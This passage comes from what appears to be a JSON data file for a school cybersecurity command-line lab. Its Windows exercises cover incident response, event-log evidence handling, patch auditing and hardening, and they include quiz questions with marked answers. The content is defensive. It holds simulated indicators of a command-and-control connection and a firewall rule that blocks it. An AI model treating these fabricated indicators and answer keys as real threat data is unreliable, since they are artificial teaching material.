      "type": "info",
      "title": "Read the incident alert",
      "instruction": "<b>🚨 INCIDENT ALERT</b><br>The security monitor reports that <b>STUDENT-PC01</b> is sending data to an unknown address overnight.<br><br>You are the <b>first responder</b>. Your job: <b>confirm, find, stop, and record</b>.",
      "effect": "flag:downloads"
     },
     {
      "type": "command",
      "command": "hostname",
      "output": "STUDENT-PC01",
      "title": "Confirm which computer this is",
      "whatItDoes": "This prints the name of the computer. Always confirm you are on the right machine before you change anything.",
      "role": "Confirming the host name makes sure the incident report is about the right machine."
     },
     {
      "type": "command",
      "command": "whoami",
      "output": "student-pc01\\student",
      "title": "Confirm who you are logged in as",
      "whatItDoes": "This shows the account you are using right now, so your report states exactly who did the work.",
      "role": "Confirming the current user shows whose account may have been abused in the incident."
     },
     {
      "type": "command",
      "command": "ipconfig /displaydns",
      "output": "Windows IP Configuration\n\n    update.microsoft.com\n    ----------------------------------------\n    Record Name . . . . . : update.microsoft.com\n    Record Type . . . . . : 1\n    Time To Live  . . . . : 214\n    A (Host) Record . . . : 20.190.159.4\n\n    cdn-sync-update.top\n    ----------------------------------------\n    Record Name . . . . . : cdn-sync-update.top\n    Record Type . . . . . : 1\n    Time To Live  . . . . : 58\n    A (Host) Record . . . : 185.220.101.47",
      "title": "See which websites this PC looked up",
      "whatItDoes": "This shows the websites the computer recently asked about. A strange name such as <b>cdn-sync-update.top</b> is a clue.",
      "role": "The DNS cache shows which sites the PC looked up, a clue to malware contacting its server."
     },
     {
      "type": "command",
      "command": "netstat -an",
      "output": "Active Connections\n\n  Proto  Local Address          Foreign Address        State\n  TCP    192.168.1.42:49712     20.190.159.4:443       ESTABLISHED\n  TCP    192.168.1.42:50188     185.220.101.47:4444    ESTABLISHED\n  TCP    192.168.1.42:50301     192.168.1.1:53         TIME_WAIT\n  UDP    0.0.0.0:5353           *:*",
      "title": "Look for a live connection to the stranger",
      "whatItDoes": "This lists every network connection. Port <b>4444</b> to an outside address is a common sign of a hacker's remote control.",
      "effect": "toast:⚠ Live connection to 185.220.101.47 on port 4444 found",
      "role": "A live connection to an unknown address can be the command-and-control channel of malware."
     },
     {
      "type": "command",
      "command": "tasklist /v",
      "output": "Image Name         PID Session Name  Status   User Name             CPU Time  Window Title\n============== ===== ============ ======== ===================== ========= ====================\nexplorer.exe    4356 Console      Running  STUDENT-PC01\\Student  0:02:11   N/A\nsvchost.exe      892 Services     Running  NT AUTHORITY\\SYSTEM   0:00:09   N/A\nsvchost32.exe   6120 Console      Running  STUDENT-PC01\\Student  0:07:48   N/A\nchrome.exe      7210 Console      Running  STUDENT-PC01\\Student  0:01:03   Inbox - Google Chrome",
      "title": "List programs with details",
      "whatItDoes": "This lists running programs with their owner and how much processor time each used. Look for names that copy a real one.",
      "role": "A detailed process list shows who owns each program and helps find the fake one."
     },
     {
      "type": "info",
      "title": "Decide: which program is the intruder?",
      "instruction": "<b>Decision point</b><br>Which program from the list looks like the intruder?",
      "choices": [
       {
        "text": "explorer.exe – it draws the desktop",
        "feedback": "explorer.exe is the normal Windows desktop. It runs on every PC."
       },
       {
        "text": "svchost32.exe – a fake copy of svchost.exe",
        "correct": true,
        "feedback": "The real Windows program is <b>svchost.exe</b>. A look-alike name with long CPU time is a classic disguise."
       },
       {
        "text": "chrome.exe – the web browser",
        "feedback": "Chrome is a normal browser the student has open."
       }
      ]
     },
     {
      "type": "command",
      "command": "wmic process where name=\"svchost32.exe\" get ExecutablePath,ProcessId",
      "output": "ExecutablePath                                       ProcessId\nC:\\Users\\Student\\AppData\\Local\\Temp\\svchost32.exe    6120",
      "title": "Find where the fake program lives",
      "whatItDoes": "This shows the file location and the PID (process number). Real svchost lives in System32, not in a Temp folder.",
      "role": "The file path of a process shows where it really lives; system names in odd folders are fake."
     },
     {
      "type": "command",
      "command": "taskkill /PID 6120 /F",
      "output": "SUCCESS: The process with PID 6120 has been terminated.",
      "title": "Stop the fake program",
      "whatItDoes": "This force-closes the process with that PID. It is the fastest way to cut the attacker's control.",
      "effect": "toast:✔ Malicious process svchost32.exe stopped",
      "role": "Stopping the malicious process contains the incident so it cannot keep working."
     },
     {
      "type": "command",
      "command": "netsh advfirewall firewall add rule name=\"Block C2\" dir=out action=block remoteip=185.220.101.47",
      "output": "Ok.",
      "title": "Block the stranger's address",
      "whatItDoes": "This adds a firewall rule that stops the PC from sending anything to that address, even if the program starts again.",
      "effect": "toast:🛡 Outbound traffic to 185.220.101.47 is now blocked",
      "role": "A firewall rule blocks the attacker's address so the infected PC cannot talk to it again."
     },
     {
      "type": "command",
      "command": "reg query \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\"",
      "output": "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\n    OneDrive     REG_SZ    \"C:\\Users\\Student\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\" /background\n    svchost32    REG_SZ    C:\\Users\\Student\\AppData\\Local\\Temp\\svchost32.exe",
      "title": "Check how it would come back",
      "whatItDoes": "This reads the list of programs that start at login. The fake program wrote itself here so it can return after a restart.",
      "role": "Run keys show how malware would restart; finding them stops it from coming back."
     },
     {
      "type": "command",
      "command": "net user helpdesk2",
      "output": "User name                    helpdesk2\nAccount active               Yes\nAccount expires              Never\nPassword last set            9/25/2026 11:58:12 PM\nLocal Group Memberships      *Administrators       *Users\nThe command completed successfully.",
      "title": "Inspect a suspicious new account",
      "whatItDoes": "This shows details of one user account. This <b>helpdesk2</b> account was created at midnight and has full admin power.",
      "role": "A new unknown account is a backdoor; investigating it is part of incident response."
     },
     {
      "type": "info",
      "title": "Decide: what to do with the new account?",
      "instruction": "<b>Decision point</b><br>Nobody in IT created <b>helpdesk2</b>, and it is an administrator. What is the best action?",
      "choices": [
       {
        "text": "Ignore it – it is probably the IT team",
        "feedback": "Nobody confirmed that. An unknown admin account must never be trusted."
       },
       {
        "text": "Disable it now and report it",
        "correct": true,
        "feedback": "Disabling stops it being used but keeps it as evidence. Deleting would destroy proof."
       },
       {
        "text": "Give it a stronger password",
        "feedback": "A hacker's account should not be kept active at all."
       }
      ]
     },
     {
      "type": "command",
      "command": "net user helpdesk2 /active:no",
      "output": "The command completed successfully.",
      "title": "Disable the rogue account",
      "whatItDoes": "This switches the account off without deleting it, so the security team can still study it.",
      "effect": "toast:✔ Rogue admin account helpdesk2 disabled",
      "role": "Disabling the rogue account removes the attacker's way back in without deleting evidence."
     },
     {
      "type": "command",
      "command": "ping -n 2 185.220.101.47",
      "output": "Pinging 185.220.101.47 with 32 bytes of data:\nPING: transmit failed. General failure.\nPING: transmit failed. General failure.\n\nPing statistics for 185.220.101.47:\n    Packets: Sent = 2, Received = 0, Lost = 2 (100% loss)",
      "title": "Test that the block works",
      "whatItDoes": "This tries to reach the attacker's address twice. A failure proves the firewall block is working.",
      "role": "Testing the block proves the containment really works."
     },
     {
      "type": "command",
      "command": "eventcreate /T WARNING /ID 901 /L APPLICATION /SO IR-Lab /D \"Intrusion contained on STUDENT-PC01\"",
      "output": "SUCCESS: An event of type 'WARNING' was created in the 'APPLICATION' log with 'IR-Lab' as the source.",
      "title": "Write the incident in the log",
      "whatItDoes": "This adds a written note to the Windows event log so there is a permanent record of what you found and did.",
      "role": "Writing the incident in the log keeps a record for the report and for later audits."
     },
     {
      "type": "command",
      "command": "gpupdate /force",
      "output": "Updating policy...\n\nComputer Policy update has completed successfully.\nUser Policy update has completed successfully.",
      "title": "Refresh the security rules",
      "whatItDoes": "This makes Windows re-apply all company security policies, undoing any settings the attacker may have changed.",
      "effect": "toast:✔ Incident contained – report ready",
      "role": "Refreshing policies makes sure all new security rules are applied now."
     }
    ],
    "outro": "<b>Incident contained!</b><br><br>You followed the first-responder routine: <b>confirm</b> the machine, <b>find</b> the fake process and its connection, <b>stop</b> it, <b>block</b> the attacker, <b>disable</b> the rogue account and <b>record</b> everything.<br><br>Acting fast <i>and</i> keeping evidence is what makes a good incident response."
   },
   {
    "id": "CMDLAB-10",
    "number": 10,
    "title": "CYBER CMD LAB-10: Windows Event Logs",
    "topic": "Log Analysis: Read and Protect the Evidence",
    "info": "Windows writes a diary of everything that happens. Learn to list the logs, read failed logins, spot a brute-force attack, then save a protected copy for the investigation.",
    "steps": [
     {
      "type": "info",
      "title": "Read the case brief",
      "instruction": "<b>📋 CASE BRIEF</b><br>The IT manager thinks someone has been <b>guessing passwords</b> on this PC.<br><br>Your job: read the Windows <b>event logs</b>, find proof, and <b>save a safe copy</b> of the evidence."
     },
     {
      "type": "command",
      "command": "wevtutil el",
      "output": "Application\nHardwareEvents\nSecurity\nSetup\nSystem\nMicrosoft-Windows-PowerShell/Operational\nMicrosoft-Windows-TaskScheduler/Operational\nMicrosoft-Windows-Windows Defender/Operational\n...",
      "title": "List all the logs on this PC",
      "whatItDoes": "This lists every event log Windows keeps. The three big ones are <b>Application</b>, <b>System</b> and <b>Security</b>.",
      "role": "Listing the logs shows which events Windows records and where to look for evidence."
     },
     {
      "type": "command",
      "command": "wevtutil gli Security",
      "output": "name: Security\nenabled: true\nlogFileName: %SystemRoot%\\System32\\Winevt\\Logs\\Security.evtx\nretention: false\nmaxSize: 20971520\ncreationTime: 2026-01-12T08:14:22.118Z\nlastWriteTime: 2026-09-26T09:24:40.903Z\nfileSize: 20975616\nnumberOfLogRecords: 48213",
      "title": "Check the Security log's size",
      "whatItDoes": "This shows information about one log: how big it can get and how many records it holds. A full log can overwrite evidence.",
      "role": "The log size and settings show how much history is kept before old events are overwritten."
     },
     {
      "type": "command",
      "command": "auditpol /get /category:\"Logon/Logoff\"",
      "output": "System audit policy\nCategory/Subcategory                      Setting\nLogon/Logoff\n  Logon                                   Success and Failure\n  Logoff                                  Success\n  Account Lockout                         Success\n  Special Logon                           Success",
      "title": "Check what Windows is recording",
      "whatItDoes": "This shows which login events are being written to the Security log. If failures were not recorded, you would see nothing.",
      "role": "Audit policy decides which actions are recorded; if it is off, attacks leave no trace."
     },
     {
      "type": "command",
      "command": "wevtutil qe System /c:2 /rd:true /f:text",
      "output": "Event[0]:\n  Log Name: System\n  Source: Service Control Manager\n  Date: 2026-09-26T09:20:11.000\n  Event ID: 7036\n  Level: Information\n  Description: The Windows Update service entered the stopped state.\n\nEvent[1]:\n  Log Name: System\n  Source: EventLog\n  Date: 2026-09-26T07:30:14.000\n  Event ID: 6013\n  Description: The system uptime is 604812 seconds.",
      "title": "Read the 2 newest System events",
      "whatItDoes": "This prints the 2 most recent System log entries, newest first. System events show services starting, stopping and restarts.",
      "role": "System events show crashes, restarts and service changes that can reveal attacks."
     },
     {
      "type": "command",
      "command": "wevtutil qe Application /c:2 /rd:true /f:text",
      "output": "Event[0]:\n  Log Name: Application\n  Source: Application Error\n  Date: 2026-09-26T08:51:03.000\n  Event ID: 1000\n  Description: Faulting application name: updater_x86.exe, version: 1.0.0.0\n\nEvent[1]:\n  Log Name: Application\n  Source: Windows Error Reporting\n  Date: 2026-09-26T08:51:06.000\n  Event ID: 1001\n  Description: Fault bucket 1442891, type 5",
      "title": "Read the 2 newest Application events",
      "whatItDoes": "This prints recent program events. A crashing, unknown program such as <b>updater_x86.exe</b> may be worth investigating.",
      "role": "Application events show program errors and warnings, clues to failed exploits."
     },
     {
      "type": "info",
      "title": "Decide: what does Event ID 4625 mean?",
      "instruction": "<b>Decision point</b><br>You are about to search for <b>Event ID 4625</b> in the Security log. What does it record?",
      "choices": [
       {
        "text": "A successful login",
        "feedback": "A successful login is Event ID 4624."
       },
       {
        "text": "A FAILED login attempt",
        "correct": true,
        "feedback": "4625 = an account failed to log on. Many 4625 events close together point to password guessing."
       },
       {
        "text": "The audit log was cleared",
        "feedback": "Clearing the log is Event ID 1102."
       }
      ]
     },
     {
      "type": "command",
      "command": "wevtutil qe Security /q:\"*[System[(EventID=4625)]]\" /c:2 /f:text",
      "output": "Event[0]:\n  Log Name: Security\n  Date: 2026-09-26T02:14:51.000\n  Event ID: 4625\n  Description: An account failed to log on.\n    Account Name: admin\n    Failure Reason: Unknown user name or bad password.\n    Source Network Address: 192.168.1.88\n\nEvent[1]:\n  Date: 2026-09-26T02:14:49.000\n  Event ID: 4625\n    Account Name: administrator\n    Source Network Address: 192.168.1.88",
      "title": "Search for failed logins",
      "whatItDoes": "This filters the Security log to show only failed logins. The same address (192.168.1.88) tried different account names.",
      "effect": "toast:⚠ Repeated failed logins from 192.168.1.88",
      "role": "Event 4625 means a failed login; many of them are a sign of password guessing."
     },
     {
      "type": "info",
      "title": "Decide: what is this pattern?",
      "instruction": "<b>Decision point</b><br>The same address failed <b>40 times in 2 minutes</b>, trying names like admin and administrator. What is happening?",
      "choices": [
       {
        "text": "Someone mistyping a password",
        "feedback": "One person would not try 40 different attempts in 2 minutes."
       },
       {
        "text": "A brute-force password-guessing attack",
        "correct": true,
        "feedback": "Fast repeated attempts with common account names is a brute-force attack."
       },
       {
        "text": "A normal Windows update",
        "feedback": "Updates do not generate failed logins."
       }
      ]
     },
     {
      "type": "command",
      "command": "mkdir C:\\Evidence",
      "output": "",
      "title": "Create an evidence folder",
      "whatItDoes": "This makes a new folder where the saved log copy will be stored away from the working files.",
      "effect": "toast:📁 C:\\Evidence created",
      "role": "A separate evidence folder keeps copies safe from the working system."
     },
     {
      "type": "command",
      "command": "wevtutil epl Security C:\\Evidence\\sec_backup.evtx",
      "output": "",
      "title": "Export a copy of the Security log",
      "whatItDoes": "This saves a full copy of the Security log into a file. Investigators work on the copy and never on the original.",
      "effect": "toast:✔ Security log exported to C:\\Evidence",
      "role": "Exporting a log keeps a copy of the evidence before anything can overwrite it."
     },
     {
      "type": "command",
      "command": "certutil -hashfile C:\\Evidence\\sec_backup.evtx SHA1",
      "output": "SHA1 hash of C:\\Evidence\\sec_backup.evtx:\n7c4a8d09ca3762af61e59520943dc26494f8941b\nCertUtil: -hashfile command completed successfully.",
      "title": "Fingerprint the evidence file",
      "whatItDoes": "This creates a unique code for the file. If anyone changes even one letter later, the code would change, proving tampering.",
      "role": "A hash proves the evidence copy has not changed since it was taken (integrity)."
     },
     {
      "type": "command",
      "command": "attrib +r C:\\Evidence\\sec_backup.evtx",
      "output": "",
      "title": "Make the evidence read-only",
      "whatItDoes": "This marks the file read-only so it cannot be edited by accident.",
      "effect": "toast:🔒 Evidence file is now read-only",
      "role": "Read-only protection stops anyone from altering the evidence by accident."
     },
     {
      "type": "command",
      "command": "icacls C:\\Evidence /inheritance:r",
      "output": "processed file: C:\\Evidence\nSuccessfully processed 1 files; Failed processing 0 files",
      "title": "Limit who can open the folder",
      "whatItDoes": "This removes permissions the folder inherited from its parent, so access can be set to only the investigators.",
      "role": "Restricting who can open the folder keeps evidence confidential and trustworthy (chain of custody)."
     },
     {
      "type": "command",
      "command": "wevtutil sl Security /ms:41943040",
      "output": "",
      "title": "Make the Security log bigger",
      "whatItDoes": "This raises the Security log limit to 40 MB so new events do not overwrite old ones during an attack.",
      "effect": "toast:✔ Security log can now grow to 40 MB",
      "role": "A bigger log keeps more history, so old attacks are not overwritten and lost."
     },
     {
      "type": "command",
      "command": "time /t",
      "output": "10:42 AM",
      "title": "Note the time in your report",
      "whatItDoes": "This prints the current time. Reports must say exactly <i>when</i> evidence was collected.",
      "effect": "toast:✔ Evidence preserved",
      "role": "Recording the time makes the evidence timeline accurate for the report."
     }
    ],
    "outro": "<b>Evidence secured!</b><br><br>You read the Windows logs, spotted a brute-force pattern in the failed logins, then <b>exported, fingerprinted, locked</b> and protected the evidence.<br><br>Good logs plus untouched evidence are what let defenders prove what really happened."
   },
   {
    "id": "CMDLAB-11",
    "number": 11,
    "title": "CYBER CMD LAB-11: Patch & Vulnerability Check",
    "topic": "Patching: Find Missing Updates and Weak Spots",
    "info": "Most attacks use holes that already have a fix. Check this PC's Windows version, installed updates, update service and old software, then fix what you find.",
    "folders": {
     "downloads": {
      "files": [
       {
        "name": "jre-8u151-windows-x64.exe",
        "type": "exe",
        "size": "61.4 MB",
        "date": "11/14/2017 3:22 PM"
       },
       {
        "name": "Wireshark-4.2.5-x64.exe",
        "type": "exe",
        "size": "54.2 MB",
        "date": "8/31/2026 9:47 AM"
       },
       {
        "name": "Invoice_0932.pdf",
        "type": "pdf",
        "size": "112 KB",
        "date": "9/1/2026 4:20 PM"
       }
      ]
     }
    },
    "steps": [
     {
      "type": "info",
      "title": "Read the audit request",
      "instruction": "<b>🔍 SECURITY AUDIT</b><br>The school is being audited. Your task is to find out if <b>STUDENT-PC01</b> is <b>fully patched</b>.<br><br>You will check, find the weak spots, then fix them.",
      "effect": "open:downloads"
     },
     {
      "type": "command",
      "command": "wmic os get Caption,Version,BuildNumber,LastBootUpTime",
      "output": "BuildNumber  Caption                   LastBootUpTime              Version\n22631        Microsoft Windows 11 Pro  20260919073012.500000+180   10.0.22631",
      "title": "Check the Windows version",
      "whatItDoes": "This shows the Windows edition, version number and the last time it restarted. Old versions stop getting security fixes.",
      "role": "Old Windows versions stop receiving security updates, so version checks are the start of patch management."
     },
     {
      "type": "command",
      "command": "wmic qfe list brief",
      "output": "Description      HotFixID   InstalledOn\nUpdate           KB5039212  6/12/2026\nSecurity Update  KB5040442  7/9/2026\nUpdate           KB5041585  8/13/2026",
      "title": "List installed updates",
      "whatItDoes": "This lists the security updates (hotfixes) installed. The newest is from <b>August</b>, so September's update is missing.",
      "role": "The hotfix list shows which security updates are installed and which are missing."
     },
     {
      "type": "command",
      "command": "wmic bios get serialnumber,smbiosbiosversion",
      "output": "SerialNumber  SMBIOSBIOSVersion\nPF3K29XT      N3KET42W (1.28 )",
      "title": "Check the firmware version",
      "whatItDoes": "This shows the BIOS (firmware) version. Firmware can also have security holes and needs updating.",
      "role": "Firmware (BIOS) can have security holes too, and it must be kept up to date."
     },
     {
      "type": "command",
      "command": "sc query wuauserv",
      "output": "SERVICE_NAME: wuauserv\n        TYPE               : 20  WIN32_SHARE_PROCESS\n        STATE              : 1  STOPPED\n        WIN32_EXIT_CODE    : 0  (0x0)",
      "title": "Is the update service running?",
      "whatItDoes": "This shows if the Windows Update service (wuauserv) is running. It is <b>STOPPED</b>, so no updates can install.",
      "effect": "toast:⚠ Windows Update service is STOPPED",
      "role": "If the update service is stopped, no patches install, which leaves known holes open."
     },
     {
      "type": "command",
      "command": "sc qc wuauserv",
      "output": "[SC] QueryServiceConfig SUCCESS\nSERVICE_NAME: wuauserv\n        TYPE               : 20  WIN32_SHARE_PROCESS\n        START_TYPE         : 4   DISABLED\n        ERROR_CONTROL      : 1   NORMAL\n        BINARY_PATH_NAME   : C:\\Windows\\system32\\svchost.exe -k netsvcs -p\n        DISPLAY_NAME       : Windows Update",
      "title": "How is the service set up?",
      "whatItDoes": "This shows how the service starts. <b>DISABLED</b> means it will never start by itself.",
      "role": "A disabled service never starts by itself, so updates silently stop; auditors always check this."
     },
     {
      "type": "info",
      "title": "Decide: does this matter?",
      "instruction": "<b>Decision point</b><br>Windows Update is <b>DISABLED</b>. Does this matter for security?",
      "choices": [
       {
        "text": "No – updates are only for new features",
        "feedback": "Updates mainly deliver security fixes for holes attackers already know."
       },
       {
        "text": "Yes – the PC cannot get security fixes",
        "correct": true,
        "feedback": "Without Windows Update, known holes stay open. It must be switched back on."
       },
       {
        "text": "Only if the PC is old",
        "feedback": "Every PC needs updates, old or new."
       }
      ]
     },
     {
      "type": "command",
      "command": "sc config wuauserv start= auto",
      "output": "[SC] ChangeServiceConfig SUCCESS",
      "title": "Set updates to start automatically",
      "whatItDoes": "This changes the service so it starts by itself every time Windows boots.",
      "effect": "toast:✔ Windows Update set to AUTOMATIC",
      "role": "Setting updates to automatic makes patching happen without relying on people."
     },
     {
      "type": "command",
      "command": "net start wuauserv",
      "output": "The Windows Update service is starting.\nThe Windows Update service was started successfully.",
      "title": "Start the update service now",
      "whatItDoes": "This starts the service right away, without waiting for a restart.",
      "role": "Starting the service now begins closing the known security holes immediately."
     },
     {
      "type": "command",
      "command": "reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\WindowsUpdate\\Auto Update\" /v AUOptions",
      "output": "HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\WindowsUpdate\\Auto Update\n    AUOptions    REG_DWORD    0x1",
      "title": "Check the update policy setting",
      "whatItDoes": "This reads one registry setting. <b>0x1</b> means \"never check for updates\"; the secure value is <b>0x4</b> (install automatically).",
      "role": "The update policy decides whether Windows checks for patches at all; the safe value keeps it on."
     },
     {
      "type": "command",
      "command": "usoclient StartScan",
      "output": "",
      "title": "Ask Windows to look for updates",
      "whatItDoes": "This tells Windows Update to start searching for missing updates right now.",
      "effect": "toast:🔄 Update scan requested",
      "role": "Forcing a scan finds missing patches right away, shrinking the time attackers have."
     },
     {
      "type": "command",
      "command": "wmic product get name,version",
      "output": "Name                              Version\nJava 8 Update 151                 8.0.1510.12\n7-Zip 19.00 (x64)                 19.00.00.0\nVLC media player                  3.0.8\nMicrosoft Edge                    128.0.2739.67",
      "title": "List the installed software",
      "whatItDoes": "This lists installed programs and versions. Old versions of Java, 7-Zip or VLC often have known security holes.",
      "role": "Old software versions have known flaws, so an inventory of installed software finds what needs patching."
     },
     {
      "type": "info",
      "title": "Decide: which program is riskiest?",
      "instruction": "<b>Decision point</b><br>Which installed program is the <b>biggest security risk</b>?",
      "choices": [
       {
        "text": "Java 8 Update 151 (released in 2017)",
        "correct": true,
        "feedback": "Java 8u151 is almost ten years old and has many public exploits. It should be updated or removed."
       },
       {
        "text": "Microsoft Edge 128",
        "feedback": "Edge updates itself automatically and is recent."
       },
       {
        "text": "Windows Calculator",
        "feedback": "Calculator does not connect to the network."
       }
      ],
      "effect": "flag:downloads"
     },
     {
      "type": "command",
      "command": "dism /online /get-featureinfo /featurename:SMB1Protocol",
      "output": "Deployment Image Servicing and Management tool\nVersion: 10.0.22621.2792\n\nFeature Information:\nFeature Name : SMB1Protocol\nDisplay Name : SMB 1.0/CIFS File Sharing Support\nRestart Required : Possible\nState : Enabled",
      "title": "Check an old, risky feature",
      "whatItDoes": "SMB 1 is a 1980s file-sharing method used by ransomware like WannaCry. This shows it is still <b>Enabled</b>.",
      "role": "SMB1 is an old protocol that ransomware like WannaCry used, so checking it finds a known risk."
     },
     {
      "type": "command",
      "command": "dism /online /disable-feature /featurename:SMB1Protocol /norestart",
      "output": "Deployment Image Servicing and Management tool\n\nDisabling feature(s)\n[==========================100.0%==========================]\nThe operation completed successfully.\nRestart is required to complete this operation.",
      "title": "Turn off the old feature",
      "whatItDoes": "This switches SMB 1 off. Turning off features nobody needs shrinks the attack surface.",
      "effect": "toast:✔ SMB 1 disabled (restart needed)",
      "role": "Turning off features nobody needs reduces the attack surface."
     },
     {
      "type": "command",
      "command": "net statistics workstation",
      "output": "Workstation Statistics for \\\\STUDENT-PC01\n\nStatistics since 9/19/2026 7:30:12 AM\n\n  Bytes received                     2,885,716,210\n  Bytes transmitted                  611,082,992\n  Network errors                     0",
      "title": "Check the last restart date",
      "whatItDoes": "The first line shows the day the PC last restarted: <b>7 days ago</b>. Updates only finish after a restart.",
      "role": "Many patches finish only after a restart, so the last restart date shows if the PC is truly patched."
     },
     {
      "type": "command",
      "command": "reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections",
      "output": "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\n    fDenyTSConnections    REG_DWORD    0x1",
      "title": "Check that remote desktop is off",
      "whatItDoes": "<b>0x1</b> means remote desktop connections are blocked, which is the safe setting.",
      "effect": "toast:✔ Patch audit complete",
      "role": "Remote Desktop should be off unless needed, because exposed remote access is a top attack route."
     }
    ],
    "outro": "<b>Patch audit complete!</b><br><br>You checked the Windows version, installed updates, firmware, update service, risky software and old features. Then you <b>switched updates back on</b> and removed an old risky feature.<br><br>Patching quickly closes the doors attackers already know about."
   },
   {
    "id": "CMDLAB-12",
    "number": 12,
    "title": "CYBER CMD LAB-12: Windows Hardening",
    "topic": "Hardening: Close the Doors an Attacker Could Use",
    "info": "A new PC is not safe until it is hardened. Find open shares, risky services, the guest account and weak password rules, then switch each one off or stronger.",
    "steps": [
     {
      "type": "info",
      "title": "Read the hardening checklist",
      "instruction": "<b>🛡 HARDENING CHECKLIST</b><br>A new PC arrived with the default settings. Before it joins the network you must <b>close every unneeded door</b>.<br><br>You will check shares, services, accounts, passwords and auto-run."
     },
     {
      "type": "command",
      "command": "net share",
      "output": "Share name   Resource                  Remark\n-------------------------------------------------------------\nC$           C:\\                       Default share\nIPC$                                   Remote IPC\nADMIN$       C:\\Windows                Remote Admin\nPublic       C:\\Users\\Student\\Public   Everyone: Full Control\nThe command completed successfully.",
      "title": "List shared folders",
      "whatItDoes": "This shows every folder other computers can open. Anything shared to <b>Everyone</b> is a risk.",
      "effect": "toast:⚠ Folder \"Public\" is shared with Everyone",
      "role": "Shares open to Everyone let anyone on the network read your files, so they are audited first."
     },
     {
      "type": "info",
      "title": "Decide: which share is risky?",
      "instruction": "<b>Decision point</b><br>Which share is the biggest risk?",
      "choices": [
       {
        "text": "IPC$ – Remote IPC",
        "feedback": "IPC$ is a standard Windows share needed for system communication."
       },
       {
        "text": "Public – Everyone: Full Control",
        "correct": true,
        "feedback": "Anyone on the network can read, change or delete files in it."
       },
       {
        "text": "ADMIN$ – Remote Admin",
        "feedback": "It is a default admin share that only administrators can use."
       }
      ]
     },
     {
      "type": "command",
      "command": "net share Public /delete",
      "output": "Public was deleted successfully.",
      "title": "Stop sharing the risky folder",
      "whatItDoes": "This removes the share. The folder stays on the PC but no one on the network can reach it.",
      "effect": "toast:✔ Share \"Public\" removed",
      "role": "Removing an unneeded share closes a way into the data (least privilege)."
     },
     {
      "type": "command",
      "command": "sc query RemoteRegistry",
      "output": "SERVICE_NAME: RemoteRegistry\n        TYPE               : 20  WIN32_SHARE_PROCESS\n        STATE              : 4  RUNNING",
      "title": "Check a risky service",
      "whatItDoes": "Remote Registry lets another computer change this PC's settings across the network. It is <b>RUNNING</b>.",
      "role": "Remote Registry lets other computers change this PC, so it is checked as a risky service."
     },
     {
      "type": "command",
      "command": "sc stop RemoteRegistry",
      "output": "SERVICE_NAME: RemoteRegistry\n        TYPE               : 20  WIN32_SHARE_PROCESS\n        STATE              : 3  STOP_PENDING",
      "title": "Stop the risky service",
      "whatItDoes": "This stops the service right now.",
      "role": "Stopping a risky service closes the door immediately."
     },
     {
      "type": "command",
      "command": "sc config RemoteRegistry start= disabled",
      "output": "[SC] ChangeServiceConfig SUCCESS",
      "title": "Keep it off after restart",
      "whatItDoes": "This sets the service to <b>disabled</b>, so it can never start again by itself.",
      "effect": "toast:✔ Remote Registry disabled",
      "role": "Disabling it makes sure it cannot start again after a restart (hardening must last)."
     },
     {
      "type": "command",
      "command": "net user guest",
      "output": "User name                    Guest\nAccount active               Yes\nAccount expires              Never\nPassword required            No\nLocal Group Memberships      *Guests\nThe command completed successfully.",
      "title": "Inspect the Guest account",
      "whatItDoes": "The Guest account needs no password. It is <b>active</b>, which means anyone could use it.",
      "role": "A Guest account with no password lets anyone use the PC, so it is inspected."
     },
     {
      "type": "info",
      "title": "Decide: what to do with Guest?",
      "instruction": "<b>Decision point</b><br>The Guest account is active and needs no password. Best action?",
      "choices": [
       {
        "text": "Leave it – guests need to log in",
        "feedback": "Visitors should use a separate visitor network, not this account."
       },
       {
        "text": "Disable the Guest account",
        "correct": true,
        "feedback": "A disabled account cannot be used by anyone."
       },
       {
        "text": "Rename it to Visitor",
        "feedback": "Renaming does not make it safer."
       }
      ]
     },
     {
      "type": "command",
      "command": "net user guest /active:no",
      "output": "The command completed successfully.",
      "title": "Disable the Guest account",
      "whatItDoes": "This switches the Guest account off.",
      "effect": "toast:✔ Guest account disabled",
      "role": "Disabling the Guest account removes anonymous access."
     },
     {
      "type": "command",
      "command": "reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\" /v RunAsPPL",
      "output": "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Lsa\n    RunAsPPL    REG_DWORD    0x0",
      "title": "Check password-theft protection",
      "whatItDoes": "LSA holds login secrets in memory. <b>RunAsPPL = 0</b> means it is not protected from theft tools.",
      "role": "LSA protection stops tools like Mimikatz from reading passwords out of memory."
     },
     {
      "type": "command",
      "command": "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\" /v RunAsPPL /t REG_DWORD /d 1 /f",
      "output": "The operation completed successfully.",
      "title": "Protect the login secrets",
      "whatItDoes": "This changes the setting to <b>1</b> (on), so tools can no longer read passwords from memory easily.",
      "role": "Turning on LSA protection makes password theft from memory much harder."
     },
     {
      "type": "command",
      "command": "secedit /export /cfg C:\\secpol.cfg",
      "output": "The task has completed successfully.\nSee log %windir%\\security\\logs\\scesrv.log for detail info.",
      "title": "Export the security policy",
      "whatItDoes": "This saves the PC's security policy to a text file so you can read it.",
      "role": "Exporting the policy lets you read and audit the exact security settings."
     },
     {
      "type": "command",
      "command": "findstr \"MinimumPasswordLength\" C:\\secpol.cfg",
      "output": "MinimumPasswordLength = 0",
      "title": "Check the password length rule",
      "whatItDoes": "This pulls one line from the policy file. A minimum length of <b>0</b> allows empty passwords.",
      "effect": "toast:⚠ Minimum password length is 0",
      "role": "Short minimum passwords are easy to guess, so the length rule is checked."
     },
     {
      "type": "command",
      "command": "net accounts /minpwlen:10",
      "output": "The command completed successfully.",
      "title": "Require 10-character passwords",
      "whatItDoes": "This sets the minimum password length to 10 characters.",
      "effect": "toast:✔ Minimum password length set to 10",
      "role": "A 10-character minimum makes every new password harder to guess."
     },
     {
      "type": "command",
      "command": "netsh advfirewall set allprofiles state on",
      "output": "Ok.",
      "title": "Turn the firewall on everywhere",
